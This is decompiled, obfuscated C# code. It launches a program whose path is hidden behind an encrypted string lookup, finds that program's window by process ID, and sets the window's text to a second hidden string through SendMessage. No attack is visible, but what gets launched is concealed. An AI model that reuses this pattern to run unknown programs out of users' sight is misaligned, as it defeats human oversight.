using System;
using System.Diagnostics;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;

public sealed class GClass5
{
	private delegate bool Delegate2(IntPtr intptr_0, IntPtr intptr_1);

	private sealed class Class132
	{
		public int int_0;

		public IntPtr intptr_0;

		internal bool method_0(IntPtr intptr_1, IntPtr intptr_2)
		{
			GetWindowThreadProcessId(intptr_1, out var uint_);
			if (uint_ == int_0)
			{
				intptr_0 = intptr_1;
				return false;
			}
			return true;
		}
	}

	[DllImport("user32.dll", SetLastError = true)]
	private static extern IntPtr FindWindow(string string_0, string string_1);

	[DllImport("user32.dll", CharSet = CharSet.Auto, SetLastError = true)]
	private static extern IntPtr SendMessage(IntPtr intptr_0, uint uint_0, int int_0, StringBuilder stringBuilder_0);

	[DllImport("user32.dll")]
	[return: MarshalAs(UnmanagedType.Bool)]
	private static extern bool EnumWindows(Delegate2 delegate2_0, IntPtr intptr_0);

	[DllImport("user32.dll")]
	private static extern uint GetWindowThreadProcessId(IntPtr intptr_0, out uint uint_0);

	private static void smethod_0(IntPtr intptr_0, string string_0)
	{
		if (intptr_0 != IntPtr.Zero)
		{
			StringBuilder stringBuilder = new StringBuilder();
			stringBuilder.Append(string_0);
			SendMessage(intptr_0, 12u, 0, stringBuilder);
		}
	}

	private static IntPtr smethod_1(int int_0)
	{
		Class132 obj = new Class132
		{
			int_0 = int_0,
			intptr_0 = IntPtr.Zero
		};
		EnumWindows(obj.method_0, IntPtr.Zero);
		return obj.intptr_0;
	}

	public static void smethod_2()
	{
		Process process = Process.Start(Class439.smethod_0(-435259056));
		if (process != null)
		{
			process.WaitForInputIdle();
			Thread.Sleep(10000);
			smethod_0(smethod_1(process.Id), Class439.smethod_0(-435259129));
		}
	}
}
